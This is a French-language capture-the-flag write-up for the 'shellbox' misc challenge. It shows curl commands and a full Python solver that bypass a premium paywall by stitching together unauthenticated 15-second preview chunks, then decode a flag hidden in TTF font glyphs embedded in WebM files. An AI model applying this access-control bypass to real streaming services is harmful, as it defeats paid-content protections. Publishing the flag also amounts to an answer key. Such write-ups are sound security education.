# shellbox — contourner le paywall et lire ce que les polices cachent

shellbox est un challenge misc (id 122, 500 pts, dynamic) de l'auteur y8w3ly, accessible sur `https://misc-shellbox.challenges.bsides.shellmates.club`. Le service s'affiche comme une petite plateforme de streaming vidéo avec un niveau premium. L'énoncé nous prévient : les vidéos gratuites se lisent normalement, les vidéos premium sont bloquées derrière un abonnement, et il faut trouver un moyen de passer outre pour récupérer ce qu'elles cachent. Le flag attendu est `shellmates{guessy_nah?}`.

## Un paywall qui ne vit que dans le navigateur

Deux objectifs se dessinent derrière la description : contourner le paywall pour accéder aux vidéos premium, puis récupérer ce qu'elles cachent, autrement dit extraire le flag d'une vidéo qui ne l'affiche probablement pas directement à l'écran. Dès qu'on clique sur le bouton « Subscribe », un simple toast côté client répond `Payments are disabled in this demo`. Il n'y a donc aucun paiement à détourner : soit toute la logique d'autorisation est côté serveur, soit elle est mal répartie entre le front et le serveur.

La page d'accueil charge `/static/app.js`, et deux endpoints ressortent immédiatement :

- `GET /api/videos`, qui renvoie le catalogue avec pour chaque entrée `id`, `title`, `duration_seconds`, `premium` et `thumbnail_url` ;
- `/video/{id}/stream`, utilisé par le lecteur pour les vidéos gratuites.

Un `curl` sur le catalogue liste 9 vidéos, dont 3 portent `"premium": true` :

| Titre | ID | Durée | Premium |
|---|---|---:|---|
| The Vault: Director's Cut | `7f4c2b1e-9d3a-4e6f-b8c2-1a5d9e7f3c77` | 48 s | oui |
| Aurora: Behind the Scenes | `c2a8e5d1-3f7b-4c9a-a4e6-8d1b2f5c7a88` | 33 s | oui |
| The Secret Signal | `6b3d9f7a-1e5c-4a2d-b7f8-4c9e1a3d6b99` | 51 s | oui |

Comme attendu, demander le flux complet d'une vidéo premium renvoie un refus côté serveur :

```http
HTTP/1.1 403 Forbidden
content-type: application/json

{"error":"Premium subscription required"}
```

Jusque-là, rien d'anormal. Mais en lisant `app.js`, on tombe sur une fonction `attachHoverPreview()` attachée à **toutes** les cartes vidéo, y compris les cartes premium. Lorsqu'on laisse la souris sur une carte, le front tire une fenêtre de 15 secondes au hasard et appelle :

```js
fetch(`/video/seek-preview/${encodeURIComponent(video.id)}`, {
  method: "GET",
  headers: {
    "X-Seek-Start": String(start),
    "X-Seek-End": String(end)
  },
  ...
});
```

Le serveur n'a donc pas seulement exposé un endpoint de flux complet : il propose aussi une route de **prévisualisation** qui renvoie un extrait de 15 secondes, et le front l'appelle pour tout le monde sans jeton d'abonnement.

## L'endpoint de prévisualisation ne demande pas d'abonnement

On teste la route sur la première vidéo premium :

```bash
curl -sk -D - -o preview.webm \
  -H 'X-Seek-Start: 0' -H 'X-Seek-End: 15' \
  https://misc-shellbox.challenges.bsides.shellmates.club/video/seek-preview/7f4c2b1e-9d3a-4e6f-b8c2-1a5d9e7f3c77
```

La réponse est un 200 tout à fait normal :

```http
HTTP/1.1 200 OK
x-video-duration: 48
x-preview-start: 0
x-preview-end: 15
cache-control: no-store
content-type: video/webm
content-length: 465786
```

L'extrait est bien servi pour une vidéo premium, et le serveur renvoie même la durée totale dans `x-video-duration`, ce qui facilite la découpe. Le seul garde-fou visible concerne la taille de l'intervalle. Si l'on demande plus de 15 secondes :

```bash
curl -sk -H 'X-Seek-Start: 0' -H 'X-Seek-End: 48' \
  https://misc-shellbox.challenges.bsides.shellmates.club/video/seek-preview/7f4c2b1e-9d3a-4e6f-b8c2-1a5d9e7f3c77
# {"error":"Preview interval must not exceed 15 seconds"}
```

Et un intervalle incohérent donne :

```json
{"error":"Invalid preview interval: require 0 <= start < end"}
```

Mais rien n'empêche de demander **toutes** les fenêtres de 15 secondes successives. Pour une vidéo de 51 secondes, il suffit d'enchaîner `0 → 15`, `15 → 30`, `30 → 45` et `45 → 51`. On reconstitue ainsi l'intégralité de chaque vidéo premium morceau par morceau : la limite de 15 secondes est une contrainte de fonctionnalité, pas une frontière de sécurité.

Le script `solve.py` du dossier du challenge automatise cette récupération pour les 3 vidéos premium :

```bash
python3 /home/marouane/Downloads/bsidesCTF/challenges/misc/shellbox/solve.py
```

La sortie ressemble à ceci :

```text
[*] 3 videos premium dans le catalogue
[*] The Vault: Director's Cut (7f4c2b1e-..., 48 s)
    4 morceaux telecharges via /video/seek-preview
[*] Aurora: Behind the Scenes (c2a8e5d1-..., 33 s)
    3 morceaux telecharges via /video/seek-preview
[*] The Secret Signal (6b3d9f7a-..., 51 s)
    4 morceaux telecharges via /video/seek-preview
```

## Ce que transportent réellement les vidéos premium

Une fois les morceaux en local, on ne se contente pas de regarder l'image : on inspecte le conteneur avec `ffprobe`. Pour *The Vault* et *Aurora*, on ne trouve que deux pistes classiques, VP9 pour la vidéo et Opus pour l'audio. Un passage d'OCR sur les images et l'examen des spectrogrammes audio ne montrent rien de particulier : ce sont des vidéos d'ambiance sans surprise.

En revanche, chaque morceau de *The Secret Signal* embarque des pistes supplémentaires :

```text
[STREAM]
codec_name=vp9
codec_type=video

[STREAM]
codec_name=opus
codec_type=audio

[STREAM]
codec_name=ass
codec_type=subtitle
TAG:language=eng
TAG:title=Signal transcript

[STREAM]
codec_name=ttf
codec_type=attachment
TAG:filename=ShellboxBlank.ttf
TAG:mimetype=application/x-truetype-font

[STREAM]
codec_name=ttf
codec_type=attachment
TAG:filename=ShellboxSignal1.ttf
TAG:mimetype=application/x-truetype-font
```

Le champ `DESCRIPTION` du fichier reprend l'énigme :

> An isolated relay station picks up a transmission it was never meant to
> receive. **Some signals only make sense in the right type.**

Le dernier indice est un jeu de mots sur *type* : il faut lire le signal dans la bonne **police de caractères** (*typeface*), et plus largement dans le bon type de piste. Les morceaux suivants contiennent la même paire de polices, avec `ShellboxSignal2.ttf`, `ShellboxSignal3.ttf` et `ShellboxSignal4.ttf`.

### Le sous-titre et la police « Blank »

L'extraction du sous-titre du premier morceau se fait simplement :

```bash
ffmpeg -y -i seg_000_015.webm -map 0:s:0 -c:s copy seg_000_015.ass
```

Le fichier ASS contient notamment :

```ini
[V4+ Styles]
Style: Default,Shellbox Blank,28,&H00FFFFFF,...,1,2,0,2,10,10,36,1

[Events]
Dialogue: 0,0:00:03.01,0:00:09.01,Default,,0,0,0,,X
```

Le sous-titre affiche donc le caractère `X` entre 3 et 9 secondes avec la police `Shellbox Blank`. En ouvrant cette police avec `fontTools`, on comprend qu'elle est en réalité une version de DejaVu Sans dont tous les glyphes ont été vidés :

```python
from fontTools.ttLib import TTFont
ft = TTFont("ShellboxBlank.ttf")
print(ft["maxp"].numGlyphs)          # 6253
g = ft["glyf"][ft.getBestCmap()[ord("X")]]
print(g.numberOfContours)            # 0  -> le glyphe X est vide
```

Le `X` du sous-titre ne dessine donc rien : c'est une piste volontairement invisible dans le lecteur.

### Le glyphe X des polices « Signal » dessine le flag

Chaque morceau attache aussi une police `ShellboxSignalN.ttf`, minuscule (1,2 Ko). En l'ouvrant avec `fontTools` :

```python
from fontTools.ttLib import TTFont
ft = TTFont("ShellboxSignal1.ttf")
print(ft.getGlyphOrder())            # ['.notdef', 'X']
print(ft.getBestCmap())              # {88: 'X'}
g = ft["glyf"]["X"]
print(g.numberOfContours, g.xMax)    # 7 6584   (largeur de l'avance : 6758)
```

Contrairement à la police *Blank*, le glyphe `X` de `ShellboxSignalN` est rempli de contours. Il ne représente pas une lettre unique : c'est un glyphe géant contenant plusieurs caractères mis bout à bout, et la somme des avances (`hmtx`) est d'ailleurs énorme (~6758 unités pour un em de 2048). Il suffit de rendre le caractère `X` avec chacune de ces polices, puis de concaténer les images dans l'ordre des morceaux pour voir apparaître le message :

![Rendu du glyphe X avec les quatre polices ShellboxSignal](img/bsides/shellbox-signal-fonts.png)

Pour automatiser proprement le décodage, `solve.py` évite l'OCR, qui confond facilement `u` avec `Y` et `s` avec `5`. Il exploite le fait que les contours des polices `ShellboxSignal` sont des copies exactes des glyphes de DejaVu Sans, simplement translatés horizontalement :

```python
# Principe (voir solve.py pour la version complète)
# 1. On extrait les contours du glyphe 'X' de la police signal.
# 2. On regroupe les contours qui se chevauchent en x : chaque groupe = un caractère.
# 3. Pour chaque groupe, on compare l'ensemble des points (relatifs à x_min)
#    à ceux des glyphes de DejaVuSans.ttf.
# 4. On lit le caractère correspondant dans la cmap.
```

Les quatre morceaux donnent ainsi :

| Morceau | Police | Texte dessiné |
|---|---|---|
| 0–15 s | `ShellboxSignal1.ttf` | `shellm` |
| 15–30 s | `ShellboxSignal2.ttf` | `ates{g` |
| 30–45 s | `ShellboxSignal3.ttf` | `uessy_` |
| 45–51 s | `ShellboxSignal4.ttf` | `nah?}` |

En concaténant dans l'ordre chronologique, on obtient `shellm + ates{g + uessy_ + nah?} = shellmates{guessy_nah?}`.

## Le script de résolution

Le solveur complet ci-dessous récupère le catalogue, télécharge chaque vidéo premium par fenêtres de 15 secondes, extrait les pièces jointes et les sous-titres, puis décode les glyphes en comparant leurs contours à DejaVu Sans. Il vérifie aussi que le texte reconstitué contient bien un flag au format `shellmates{...}`.

```python
#!/usr/bin/env python3
"""
shellbox (BSides Algiers 2k26, misc, id 122) — solveur

Principe :
  1. Le catalogue /api/videos expose les vidéos premium et leur duree.
  2. /video/<id>/stream renvoie 403 pour les videos premium, MAIS
     /video/seek-preview/<id> ne verifie pas l'abonnement : il suffit de
     demander des fenetres de 15 s (limite imposee par le serveur) pour
     recuperer l'integralite de chaque video premium.
  3. Une des videos premium ("The Secret Signal") transporte des pistes
     invisibles dans le player : un sous-titre ASS ("Signal transcript",
     texte "X" dans une police volontairement vide) et des polices TTF
     attachees (ShellboxBlank.ttf + ShellboxSignal1..4.ttf, une par chunk).
  4. Le glyphe "X" de chaque police ShellboxSignal dessine en realite une
     partie du flag, avec les contours exacts de DejaVu Sans. On decode
     chaque glyphe en comparant ses contours a ceux de DejaVuSans.ttf, puis
     on concatene les morceaux dans l'ordre des chunks.

Dependances : requests, fontTools, Pillow, ffmpeg/ffprobe, DejaVuSans.ttf.
Usage : python3 solve.py
"""

import json
import os
import re
import string
import subprocess
import sys
import tempfile
import urllib3
import requests

from fontTools.ttLib import TTFont

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

BASE = os.environ.get("SHELLBOX_URL", "https://misc-shellbox.challenges.bsides.shellmates.club")
CHUNK_SECONDS = 15  # limite serveur : "Preview interval must not exceed 15 seconds"
TIMEOUT = 30


def fetch_catalog(session):
    r = session.get(f"{BASE}/api/videos", headers={"Accept": "application/json"}, timeout=TIMEOUT)
    r.raise_for_status()
    return r.json()


def download_premium_chunks(session, video, outdir):
    """Recupere une video premium morceau par morceau via seek-preview."""
    vid = video["id"]
    duration = int(video.get("duration_seconds") or video.get("duration") or 0)
    chunks = []
    for start in range(0, duration, CHUNK_SECONDS):
        end = min(start + CHUNK_SECONDS, duration)
        r = session.get(
            f"{BASE}/video/seek-preview/{vid}",
            headers={"X-Seek-Start": str(start), "X-Seek-End": str(end)},
            timeout=TIMEOUT,
        )
        if r.status_code != 200:
            raise RuntimeError(f"seek-preview {vid} [{start},{end}] -> HTTP {r.status_code}: {r.text[:200]}")
        path = os.path.join(outdir, f"{vid}_seg_{start:03d}_{end:03d}.webm")
        with open(path, "wb") as f:
            f.write(r.content)
        chunks.append({"start": start, "end": end, "path": path, "size": len(r.content)})
    return chunks


def ffprobe_streams(path):
    out = subprocess.check_output(
        [
            "ffprobe", "-v", "error", "-show_entries",
            "stream=index,codec_type,codec_name:stream_tags=filename,title",
            "-of", "json", path,
        ],
        text=True,
    )
    return json.loads(out).get("streams", [])


def extract_tracks(path, workdir, tag):
    """Extrait le sous-titre et les pieces jointes (polices) d'un WebM."""
    streams = ffprobe_streams(path)
    subtitles = [s for s in streams if s.get("codec_type") == "subtitle"]
    attachments = [s for s in streams if s.get("codec_type") == "attachment"]
    result = {"subtitles": [], "attachments": []}

    if subtitles:
        ass_path = os.path.join(workdir, f"{tag}.ass")
        subprocess.run(
            ["ffmpeg", "-y", "-loglevel", "error", "-i", path, "-map", "0:s:0", "-c:s", "copy", ass_path],
            check=True,
        )
        result["subtitles"].append(ass_path)

    # ffmpeg attend un nom de fichier de sortie pour -dump_attachment:t:N
    for idx, stream in enumerate(attachments):
        filename = (stream.get("tags") or {}).get("filename") or f"attachment_{idx}.bin"
        out_path = os.path.join(workdir, f"{tag}_t{idx}_{os.path.basename(filename)}")
        subprocess.run(
            [
                "ffmpeg", "-y", "-loglevel", "error",
                "-dump_attachment:t:%d" % idx, out_path,
                "-i", path, "-f", "null", "-",
            ],
            check=True,
        )
        result["attachments"].append({"filename": filename, "path": out_path})
    return result


# ---------------------------------------------------------------------------
# Decodage des polices "signal"
# ---------------------------------------------------------------------------

def find_dejavu_sans():
    candidates = [
        "/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf",
        "/usr/share/fonts/dejavu/DejaVuSans.ttf",
    ]
    for p in candidates:
        if os.path.isfile(p):
            return p
    try:
        p = subprocess.check_output(["fc-match", "-f", "%{file}", "DejaVu Sans"], text=True).strip()
        if p and os.path.isfile(p):
            return p
    except Exception:
        pass
    raise FileNotFoundError("DejaVuSans.ttf introuvable (necessaire pour identifier les glyphes)")


def contours_of(font, glyph_name, min_points=2):
    """Retourne les contours d'un glyphe simple sous forme de listes de points."""
    g = font["glyf"][glyph_name]
    if g.numberOfContours <= 0:
        return []
    coords = list(g.coordinates)
    contours, start = [], 0
    for end in g.endPtsOfContours:
        pts = [(int(x), int(y)) for x, y in coords[start:end + 1]]
        if len(pts) >= min_points:  # DejaVu contient parfois des contours a 1 point
            contours.append(pts)
        start = end + 1
    return contours


def contour_group_key(contours, x_min):
    """Signature invariant par translation horizontale / ordre des contours."""
    return tuple(sorted(
        (frozenset((x - x_min, y) for x, y in c) for c in contours),
        key=lambda s: (min(p[0] for p in s), min(p[1] for p in s)),
    ))


def build_reference_db(dejavu_path):
    ref = TTFont(dejavu_path)
    cmap = ref.getBestCmap()
    chars = string.ascii_letters + string.digits + "{}_?!@#$%^&*()-+=[]:;,.~"
    db = {}
    for ch in chars:
        gname = cmap.get(ord(ch))
        if not gname or gname not in ref["glyf"]:
            continue
        cs = contours_of(ref, gname)
        if not cs:
            continue
        xmin = min(x for c in cs for x, y in c)
        db.setdefault(contour_group_key(cs, xmin), []).append(ch)
    return db


def split_glyph_into_chars(contours):
    """Regroupe les contours par personnage (les contours d'un meme glyphe se chevauchent en x)."""
    boxes = [(min(x for x, y in c), max(x for x, y in c)) for c in contours]
    order = sorted(range(len(contours)), key=lambda i: boxes[i][0])
    groups, cur, cur_max = [], [], None
    for i in order:
        xmin, xmax = boxes[i]
        if cur and xmin > cur_max:
            groups.append(cur)
            cur, cur_max = [], None
        cur.append(contours[i])
        cur_max = xmax if cur_max is None else max(cur_max, xmax)
    if cur:
        groups.append(cur)
    return groups


def decode_signal_font(ttf_path, ref_db):
    """Decode la chaine dessinee dans le glyphe 'X' d'une police ShellboxSignal."""
    ft = TTFont(ttf_path)
    if "X" not in ft.getGlyphOrder():
        return ""
    contours = contours_of(ft, "X")
    if not contours:
        return ""  # police "blank" : glyphe X vide

    out = ""
    for grp in split_glyph_into_chars(contours):
        xmin = min(x for c in grp for x, y in c)
        candidates = ref_db.get(contour_group_key(grp, xmin))
        if not candidates:
            raise ValueError(f"Glyphe inconnu dans {ttf_path} (xmin={xmin})")
        out += candidates[0]
    return out


def main():
    session = requests.Session()
    session.headers["User-Agent"] = "shellbox-solver/1.0"

    workdir = tempfile.mkdtemp(prefix="shellbox_", dir="/tmp/opencode")
    print(f"[*] Dossier de travail : {workdir}")

    catalog = fetch_catalog(session)
    premium = [v for v in catalog if v.get("premium")]
    print(f"[*] {len(premium)} videos premium dans le catalogue")

    ref_db = build_reference_db(find_dejavu_sans())
    flag_parts = []

    for video in premium:
        print(f"[*] {video['title']} ({video['id']}, {video['duration_seconds']} s)")
        vdir = os.path.join(workdir, video["id"])
        os.makedirs(vdir, exist_ok=True)
        chunks = download_premium_chunks(session, video, vdir)
        print(f"    {len(chunks)} morceaux telecharges via /video/seek-preview")

        # On traite les morceaux dans l'ordre chronologique.
        chunks.sort(key=lambda c: c["start"])
        for c in chunks:
            tag = f"seg_{c['start']:03d}_{c['end']:03d}"
            tracks = extract_tracks(c["path"], vdir, tag)
            if tracks["subtitles"]:
                print(f"    [+] {tag}: sous-titre extrait -> {os.path.basename(tracks['subtitles'][0])}")
            for att in tracks["attachments"]:
                text = ""
                try:
                    text = decode_signal_font(att["path"], ref_db)
                except Exception as exc:  # police non-TTF ou glyphe absent
                    print(f"    [!] {att['filename']}: {exc}")
                if text:
                    print(f"    [+] {tag}: {att['filename']} -> {text!r}")
                    flag_parts.append(text)
                else:
                    print(f"    [.] {tag}: {att['filename']} (glyphe X vide)")

    full_text = "".join(flag_parts)
    print(f"\n[*] Texte reconstruit : {full_text}")
    m = re.search(r"shellmates\{[^}]+\}", full_text)
    if not m:
        print("[-] Aucun flag au format shellmates{...} trouve")
        sys.exit(1)
    flag = m.group(0)
    print(f"[+] FLAG : {flag}")

    # Trace de verification : on sauvegarde le texte reconstruit et les morceaux.
    with open(os.path.join(workdir, "recovered_flag.txt"), "w") as f:
        f.write(flag + "\n")
    print(f"[*] Artefacts conserves dans {workdir}")


if __name__ == "__main__":
    main()
```

Un point pratique d'outillage mérite d'être noté : `ffmpeg -f concat -c copy` échoue à remuxer les morceaux de *The Secret Signal* en WebM, car ce format n'accepte que VP8/VP9/AV1, Vorbis/Opus et WebVTT, pas les sous-titres ASS ni les pièces jointes TTF. Il faut donc traiter les morceaux un par un, ou ne remuxer que vidéo et audio dans un MKV (`-map 0:v -map 0:a -f matroska`).

## Le flag

Le flag `shellmates{guessy_nah?}` se recoupe de plusieurs façons : il est reconstitué à partir des 4 polices extraites des 4 morceaux successifs de *The Secret Signal*, chaque glyphe est identifié par correspondance exacte de contours avec DejaVu Sans, et le rendu visuel des 4 polices concaténées se lit sans ambiguïté. Le format respecte le préfixe `shellmates{...}` avec des accolades équilibrées. Les vidéos *The Vault* et *Aurora* ne contiennent pas d'autre piste cachée (uniquement VP9 + Opus), et les bips audio de *The Secret Signal* sont un simple motif répété de trois tonalités (880 Hz, 1180 Hz, 980 Hz), pas un encodage.

Le contenu `guessy_nah?` est très probablement un clin d'œil de l'auteur : « guessy ? nah », autrement dit ce n'était pas un challenge à deviner, il fallait simplement regarder le bon type de piste.

```text
shellmates{guessy_nah?}
```
